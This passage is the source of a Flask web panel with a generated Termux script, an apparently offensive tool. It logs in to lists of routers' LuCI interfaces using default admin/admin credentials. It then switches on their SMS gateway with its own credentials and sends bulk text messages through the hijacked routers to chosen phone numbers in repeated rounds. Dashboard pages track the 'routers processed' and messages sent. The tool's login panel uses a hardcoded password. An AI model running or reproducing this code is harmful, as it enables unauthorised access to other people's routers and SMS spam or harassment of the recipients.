  if(pollTimer) clearInterval(pollTimer);
  pollTimer = setInterval(async ()=>{
    await refreshStatus();
    const r = await fetch('/api/status', {cache: 'no-store'}); const d = await r.json();
    if(!d.running){
      clearInterval(pollTimer);
      document.getElementById('btnStart').disabled = false;
      document.getElementById('btnStop').disabled = true;
      await loadTargetsList();
    }
  }, 3000);
}

loadTargetsList(); loadPhones(); loadTexts(); refreshStatus();
</script>
</body>
</html>
"""

LOGS_HTML = """
<!DOCTYPE html>
<html lang="en" dir="ltr">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>As3ad Admin | Operations Log</title>
<link href="https://fonts.googleapis.com/css2?family=Inter:wght@400;500;600;700&display=swap" rel="stylesheet">
<style>
:root{--bg:#f8fafc;--card:#ffffff;--primary:#2563eb;--text:#1e293b;--muted:#64748b;--border:#e2e8f0;--success:#10b981;--danger:#ef4444}
*{box-sizing:border-box;margin:0;padding:0;font-family:'Inter',sans-serif}
body{background:var(--bg);color:var(--text);min-height:100vh}
.top{background:var(--card);border-bottom:1px solid var(--border);padding:0 24px;height:64px;display:flex;justify-content:space-between;align-items:center;position:sticky;top:0;z-index:100}
.brand{font-size:18px;font-weight:700;color:var(--primary)}
.nav-links{display:flex;gap:24px;align-items:center}
.nav-links a{text-decoration:none;font-weight:500;font-size:14px;color:var(--muted);transition:color .2s}
.nav-links a:hover{color:var(--primary)}
.nav-links a.active{color:var(--primary);font-weight:600}
.wrap{max-width:1100px;margin:0 auto;padding:32px 24px}
h1{font-size:24px;font-weight:700;margin-bottom:24px}
.info{background:#eff6ff;border:1px solid #bfdbfe;color:#1e40af;border-radius:8px;padding:16px;font-size:14px;margin-bottom:24px;line-height:1.5}
.btn{padding:10px 16px;border:none;border-radius:8px;font-weight:600;font-size:14px;cursor:pointer;display:inline-flex;align-items:center;gap:6px}
.btn-p{background:var(--primary);color:#fff}
.btn-d{background:var(--danger);color:#fff}
.btn-outline{background:#fff;border:1px solid var(--border);color:var(--text)}
.btn-outline:hover{background:var(--bg)}
.btns{display:flex;flex-wrap:wrap;gap:12px;margin-bottom:24px}
.log-item{background:var(--card);border:1px solid var(--border);border-radius:10px;padding:16px 20px;margin-bottom:12px;display:flex;align-items:center;justify-content:space-between;flex-wrap:wrap;gap:16px}
.log-item .seq{color:var(--muted);font-weight:600;font-size:14px;min-width:40px}
.log-item .target{font-family:monospace;font-size:14px;color:var(--text);flex:1;font-weight:500}
.log-item .ts{color:var(--muted);font-size:12px}
.badge{display:inline-block;padding:4px 12px;border-radius:20px;font-size:12px;font-weight:600}
.badge-ok{background:#d1fae5;color:#065f46}
.badge-fail{background:#fee2e2;color:#991b1b}
.badge-partial{background:#fef3c7;color:#92400e}
.badge-connect{background:#e0f2fe;color:#0369a1}
.empty{text-align:center;padding:40px;color:var(--muted);font-size:14px}
@media(max-width:768px){.top{padding:0 16px}.wrap{padding:20px 16px}}
</style>
</head>
<body>
<div class="top">
  <div class="brand">As3ad Admin</div>
  <div class="nav-links">
    <a href="/">Dashboard</a>
    <a href="/logs" class="active">Operations Log</a>
    <a href="/logout" style="color:var(--danger)">Logout</a>
  </div>
</div>

<div class="wrap">
  <h1>Operations Log</h1>
  <div class="btns">
    <button class="btn btn-outline" onclick="loadLogs()">Refresh</button>
    <button class="btn btn-outline" onclick="exportLogs()">Export Logs</button>
    <button class="btn btn-d" onclick="clearLogs()">Clear Logs</button>
  </div>
  <div class="info" id="logsInfo">Loading...</div>
  <div id="logsContainer"></div>
</div>

<script>
async function loadLogs(){
  try {
    const r = await fetch('/api/logs', {cache: 'no-store'}); const d = await r.json();
    const logs = d.logs || [];
    const totalTargets = logs.length;
    const totalSent = logs.reduce((sum, l) => sum + (l.total_sent || 0), 0);
    const totalOk = logs.reduce((sum, l) => sum + (l.total_ok || 0), 0);

    document.getElementById('logsInfo').innerHTML =
      `<b>Routers Processed:</b> ${totalTargets} | <b>Total SMS:</b> ${totalSent} | <b style="color:var(--success)">OK:</b> ${totalOk} | <b style="color:var(--danger)">Failed:</b> ${totalSent - totalOk}`;

    const container = document.getElementById('logsContainer');
    if(!logs.length){
      container.innerHTML = '<div class="empty">No operations logged yet. Run a job to populate this page.</div>';
      return;
    }

    container.innerHTML = logs.map(log => {
      let badgeClass = 'badge-ok';
      if(log.total_ok === 0) badgeClass = 'badge-fail';
      else if(log.total_ok < log.total_sent) badgeClass = 'badge-partial';

      return `<div class="log-item">
        <span class="seq">#${log.seq}</span>
        <span class="target">${log.target}</span>
        <span class="badge badge-connect">Connected</span>
        <span class="badge ${badgeClass}">SMS: \( {log.total_ok}/ \){log.total_sent}</span>
        <span class="ts">${log.ts}</span>
      </div>`;
    }).join('');
  } catch (err) { console.error(err); }
}

async function clearLogs(){
  if(!confirm('Delete all operations logs?')) return;
  await fetch('/api/clear-logs', {method:'POST'});
  loadLogs();
}

function exportLogs(){ window.location.href = '/api/export-logs'; }

setInterval(loadLogs, 3000); loadLogs();
</script>
</body>
</html>
"""

# ====================== Routes ======================
@app.route("/")
def index():
    if not session.get("logged_in"):
        return redirect(url_for("login"))
    return render_template_string(DASHBOARD_HTML)

@app.route("/logs")
def logs_page():
    if not session.get("logged_in"):
        return redirect(url_for("login"))
    return render_template_string(LOGS_HTML)

@app.route("/login", methods=["GET", "POST"])
def login():
    error = None
    if request.method == "POST":
        if request.form.get("username") == "As3ad" and request.form.get("password") == "As3ad":
            session["logged_in"] = True
            return redirect(url_for("index"))
        error = "Invalid username or password"
    return render_template_string(LOGIN_HTML, error=error)

@app.route("/logout")
def logout():
    session.pop("logged_in", None)
    return redirect(url_for("login"))

@app.route("/api/save-targets", methods=["POST"])
def api_save_targets():
    try:
        lines = []
        f = request.files.get("file")
        if f and f.filename:
            content = f.read().decode("utf-8", errors="ignore")
            lines.extend([l.strip() for l in content.splitlines() if l.strip()])
        paste = request.form.get("paste", "")
        if paste:
            lines.extend([l.strip() for l in paste.splitlines() if l.strip()])

        cleaned = []
        rejected = 0
        for l in lines:
            n = normalize_target(l)
            if n: cleaned.append(n)
            else: rejected += 1
        cleaned = list(dict.fromkeys(cleaned))

        if not cleaned:
            return jsonify({"error": f"No valid targets found. Rejected {rejected} lines."}), 400

        with open(TARGETS_FILE, "w", encoding="utf-8") as fh:
            fh.write("\n".join(cleaned) + "\n")
            fh.flush()
            try: os.fsync(fh.fileno())
            except Exception: pass

        msg = f"Saved {len(cleaned)} targets"
        if rejected: msg += f" (rejected {rejected})"
        return jsonify({"message": msg, "count": len(cleaned)})
    except Exception as e:
        return jsonify({"error": f"Could not save targets: {str(e)}"}), 500

@app.route("/api/targets")
def api_targets():
    return jsonify({"targets": load_lines(TARGETS_FILE), "checked": load_checked()})

@app.route("/api/phones")
def api_phones():
    return jsonify({"phones": load_lines(PHONES_FILE)})

@app.route("/api/save-phones", methods=["POST"])
def api_save_phones():
    try:
        data = request.get_json(silent=True) or {}
        cleaned = []
        rejected = 0
        for p in data.get("phones", []):
            n = normalize_phone(p)
            if n: cleaned.append(n)
            else: rejected += 1
        cleaned = list(dict.fromkeys(cleaned))

        if not cleaned:
            return jsonify({"error": f"No valid phones. Rejected {rejected}."}), 400

        with open(PHONES_FILE, "w", encoding="utf-8") as fh:
            fh.write("\n".join(cleaned) + "\n")
            fh.flush()
            try: os.fsync(fh.fileno())
            except Exception: pass

        msg = f"Saved {len(cleaned)} phone(s)"
        if rejected: msg += f" (rejected {rejected})"
        return jsonify({"message": msg, "count": len(cleaned)})
    except Exception as e:
        return jsonify({"error": f"Could not save phones: {str(e)}"}), 500

@app.route("/api/texts")
def api_texts():
    return jsonify({"texts": load_lines(TEXTS_FILE)})

@app.route("/api/save-texts", methods=["POST"])
def api_save_texts():
    try:
        data = request.get_json(silent=True) or {}
        cleaned = [t.strip() for t in data.get("texts", []) if t and t.strip()]
        with open(TEXTS_FILE, "w", encoding="utf-8") as fh:
            fh.write("\n".join(cleaned) + "\n")
            fh.flush()
            try: os.fsync(fh.fileno())
            except Exception: pass
        return jsonify({"message": f"Saved {len(cleaned)} text(s)", "count": len(cleaned)})
    except Exception as e:
        return jsonify({"error": f"Could not save texts: {str(e)}"}), 500

@app.route("/api/clear-texts", methods=["POST"])
def api_clear_texts():
    if os.path.exists(TEXTS_FILE): os.remove(TEXTS_FILE)
    return jsonify({"status": "cleared"})

@app.route("/api/logs")
def api_logs():
    ops = load_operations()
    grouped = {}
    for op in ops:
        target = op.get("target")
        if not target: continue
        if target not in grouped:
            grouped[target] = {"target": target, "seq": op.get("seq"), "ts": op.get("ts"), "total_sent": 0, "total_ok": 0}
        grouped[target]["ts"] = op.get("ts")
        grouped[target]["total_sent"] += 1
        if op.get("ok"): grouped[target]["total_ok"] += 1
    result = list(grouped.values())
    result.sort(key=lambda x: x["ts"] or "", reverse=True)
    return jsonify({"logs": result})

@app.route("/api/clear-logs", methods=["POST"])
def api_clear_logs():
    if os.path.exists(OPERATIONS_FILE): os.remove(OPERATIONS_FILE)
    return jsonify({"status": "cleared"})

@app.route("/api/export-logs")
def api_export_logs():
    if not os.path.exists(OPERATIONS_FILE): return "No logs available", 404
    with open(OPERATIONS_FILE, "r", encoding="utf-8") as f: content = f.read()
    return Response(content, mimetype="application/x-ndjson", headers={"Content-Disposition": "attachment;filename=operations_log.jsonl"})

@app.route("/api/start", methods=["POST"])
def api_start():
    if current_job.get("running"):
        return jsonify({"error": "A job is already running"}), 400

    try:
        data = request.get_json(silent=True) or {}
        phones = []
        for p in data.get("phones", []):
            n = normalize_phone(p)
            if n: phones.append(n)
        phones = list(dict.fromkeys(phones))

        if not phones:
            return jsonify({"error": "Phone numbers required"}), 400

        with open(PHONES_FILE, "w", encoding="utf-8") as fh:
            fh.write("\n".join(phones) + "\n")
            fh.flush()
            try: os.fsync(fh.fileno())
            except Exception: pass

        if not os.path.exists(TARGETS_FILE) or not load_lines(TARGETS_FILE):
            return jsonify({"error": "No targets found. Please save targets first."}), 400

        rounds = max(1, int(data.get("rounds", 10)))
        delay_between_routers = max(1, int(data.get("delay_between_routers", 5)))
        delay_between_rounds = max(1, int(data.get("delay_between_rounds", 10)))
        selected_targets = data.get("selected_targets", None)

        t = threading.Thread(
            target=run_round_robin_job,
            args=(rounds, delay_between_routers, delay_between_rounds, selected_targets),
            daemon=True
        )
        t.start()
        return jsonify({"status": "started"})
    except Exception as e:
        return jsonify({"error": str(e)}), 500

@app.route("/api/stop", methods=["POST"])
def api_stop():
    current_job["stop_requested"] = True
    save_json(JOB_STATUS_FILE, current_job)
    return jsonify({"status": "stopping"})

@app.route("/api/reset", methods=["POST"])
def api_reset():
    for f in (CHECKED_FILE, SUCCESS_FILE, JOB_STATUS_FILE):
        if os.path.exists(f): os.remove(f)
    current_job.update({
        "running": False, "stop_requested": False,
        "total": 0, "done": 0, "success": 0, "failed": 0,
        "current_target": "", "started_at": None
    })
    return jsonify({"status": "reset"})

@app.route("/api/status")
def api_status():
    disk = load_json(JOB_STATUS_FILE, {})
    status = {**current_job, **{k: disk.get(k, current_job.get(k)) for k in current_job}}
    status["success"] = load_success_count()
    return jsonify(status)

@app.route("/api/download-success")
def api_download_success():
    if not os.path.exists(SUCCESS_FILE): return "No results available", 404
    with open(SUCCESS_FILE, "r", encoding="utf-8") as f: content = f.read()
    return Response(content, mimetype="text/plain", headers={"Content-Disposition": "attachment;filename=sms_success.txt"})

@app.route("/api/termux-script")
def api_termux_script():
    phones = load_lines(PHONES_FILE) or ["+972500000000"]
    texts = load_lines(TEXTS_FILE)
    rounds = current_job.get("rounds", 10)
    dbr = current_job.get("delay_between_routers", 5)
    dbrnd = current_job.get("delay_between_rounds", 10)

    script = f'''#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# As3ad Admin - Termux Standalone (Final)

import os, sys, time, random, html, urllib.parse, re

try:
    import requests, urllib3
    urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)
except ImportError:
    print("pip install requests urllib3")
    sys.exit(1)

PHONES = {json.dumps(phones, ensure_ascii=False)}
TEXTS = {json.dumps(texts, ensure_ascii=False)}
ROUNDS = {rounds}
DELAY_BETWEEN_ROUTERS = {dbr}
DELAY_BETWEEN_ROUNDS = {dbrnd}

ROUTER_USER = "admin"
ROUTER_PASS = "admin"
SMS_USER = "smsuser"
SMS_PASS = "123456"
TARGETS_FILE = "targets.txt"
TIMEOUT = 15

def clean_text(text):
    if not text: return ""
    text = str(text).strip()
    for _ in range(3):
        text = html.unescape(text)
    text = urllib.parse.unquote(text)
    text = text.replace('+', ' ')
    replacements = {{'&#039;': "'", '&apos;': "'", '&#39;': "'", '&quot;': '"', '&#34;': '"', '&amp;': '&', '\\xa0': ' '}}
    for old, new in replacements.items():
        text = text.replace(old, new)
    text = re.sub(r'\\s+', ' ', text).strip()
    return text

def normalize(t):
    t = t.strip()
    if not t: return None
    if ":" in t:
        h, p = t.rsplit(":", 1)
        return f"{{h.strip()}}:{{p.strip()}}"
    return f"{{t.strip()}}:443"

def load_lines(path):
    if not os.path.exists(path): return []
    with open(path, "r", encoding="utf-8", errors="ignore") as f:
        return [l.strip() for l in f if l.strip() and not l.startswith("#")]

def login(session, host, port):
    for proto in ("https", "http"):
        try:
            base = f"{{proto}}://{{host}}:{{port}}"
            url = f"{{base}}/cgi-bin/luci"
            r = session.post(url, data={{"luci_username": ROUTER_USER, "luci_password": ROUTER_PASS}},
                headers={{"Content-Type": "application/x-www-form-urlencoded", "Origin": base, "Referer": url,
                         "User-Agent": "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36"}},
                timeout=TIMEOUT, allow_redirects=False, verify=False)
            if r.status_code in (301, 302):
                loc = r.headers.get("Location", "")
                if "stok=" in loc:
                    return proto, loc.split("stok=")[1].split("/")[0].split(";")[0]
            if r.status_code == 200 and "stok=" in r.url:
                return proto, r.url.split("stok=")[1].split("/")[0]
        except: continue
    return None, None

def enable_sms_gateway(session, protocol, host, port, stok):
    base = f"{{protocol}}://{{host}}:{{port}}"
    url = f"{{base}}/cgi-bin/luci/;stok={{stok}}/admin/services/sms/smsgateway"
    headers = {{
        "User-Agent": "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36",
        "Origin": base, "Referer": url + "/",
        "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8"
    }}
    try: session.get(url + "/", headers=headers, timeout=TIMEOUT)
    except: pass
    try:
        files = {{
            "cbi.submit": (None, "1"),
            "cbi.cbe.sms.gateway.enabled": (None, "1"),
            "cbid.sms.gateway.enabled": (None, "1"),
            "cbid.sms.gateway.username": (None, SMS_USER),
            "cbid.sms.gateway.password": (None, SMS_PASS),
            "cbi.apply": (None, "Save & Apply")
        }}
        r = session.post(url, files=files, headers=headers, timeout=TIMEOUT)
        if r.status_code == 200 and ("Configuration applied" in r.text or "Applying changes" in r.text or "cbi-apply" in r.text):
            return True
    except: pass
    try:
        data = {{
            "cbi.submit": "1", "cbi.cbe.sms.gateway.enabled": "1", "cbid.sms.gateway.enabled": "1",
            "cbid.sms.gateway.username": SMS_USER, "cbid.sms.gateway.password": SMS_PASS, "cbi.apply": "Save & Apply"
        }}
        headers2 = headers.copy()
        headers2["Content-Type"] = "application/x-www-form-urlencoded"
        r = session.post(url, data=data, headers=headers2, timeout=TIMEOUT)
        if r.status_code == 200: return True
    except: pass
    return False

def send_sms(session, proto, host, port, phone, text):
    text = clean_text(text)
    url = f"{{proto}}://{{host}}:{{port}}/cgi-bin/sms_send"
    params = {{"username": SMS_USER, "password": SMS_PASS, "number": phone, "text": text}}
    try:
        r = session.get(url, params=params, timeout=TIMEOUT, verify=False)
        return r.status_code == 200, (r.text or "")[:120]
    except Exception as e:
        return False, str(e)[:120]

def main():
    targets = load_lines(TARGETS_FILE)
    if not targets:
        print("Please create targets.txt first")
        return

    router_sessions = {{}}
    for t in targets:
        full = normalize(t)
        host, port = full.split(":")
        s = requests.Session(); s.verify = False
        proto, stok = login(s, host, port)
        if not stok:
            router_sessions[t] = {{"alive": False}}
            print(f"[-] Login fail: {{t}}")
            continue
        enabled = enable_sms_gateway(s, proto, host, port, stok)
        if not enabled:
            time.sleep(1)
            enabled = enable_sms_gateway(s, proto, host, port, stok)
        if not enabled:
            router_sessions[t] = {{"alive": False}}
            print(f"[-] Gateway enable fail: {{t}}")
            continue
        time.sleep(1.5)
        router_sessions[t] = {{"session": s, "protocol": proto, "host": host, "port": port, "alive": True}}
        print(f"[+] Ready: {{t}}")

    phone_idx = 0
    clean_texts = [clean_text(t) for t in TEXTS if clean_text(t)]
    print(f"\\nStarting {{ROUNDS}} rounds across {{len(targets)}} routers...")

    for rnd in range(1, ROUNDS + 1):
        print(f"--- Round {{rnd}}/{{ROUNDS}} ---")
        for i, t in enumerate(targets):
            rd = router_sessions.get(t)
            if not rd or not rd.get("alive"): continue

            phone = PHONES[phone_idx % len(PHONES)]
            phone_idx += 1
            if clean_texts:
                text = random.choice(clean_texts)
            else:
                text = f"{{i+1}}-{{rnd}}"

            ok, err = send_sms(rd["session"], rd["protocol"], rd["host"], rd["port"], phone, text)
            if not ok:
                proto, stok = login(rd["session"], rd["host"], rd["port"])
                if stok:
                    enable_sms_gateway(rd["session"], proto, rd["host"], rd["port"], stok)
                    time.sleep(1)
                    rd["protocol"] = proto
                    ok, err = send_sms(rd["session"], rd["protocol"], rd["host"], rd["port"], phone, text)
                if not ok:
                    rd["alive"] = False

            status = "OK" if ok else "FAIL"
            print(f"  [{{status}}] {{t}} -> {{phone}} | {{text}}")
            if i < len(targets) - 1:
                time.sleep(DELAY_BETWEEN_ROUTERS)

        if rnd < ROUNDS:
            time.sleep(DELAY_BETWEEN_ROUNDS)

    print("\\nFinished.")

if __name__ == "__main__":
    main()
'''
    return Response(script, mimetype="text/x-python", headers={"Content-Disposition": "attachment;filename=router_tester_termux.py"})

if __name__ == "__main__":
    port = int(os.environ.get("PORT", 10000))
    app.run(host="0.0.0.0", port=port)
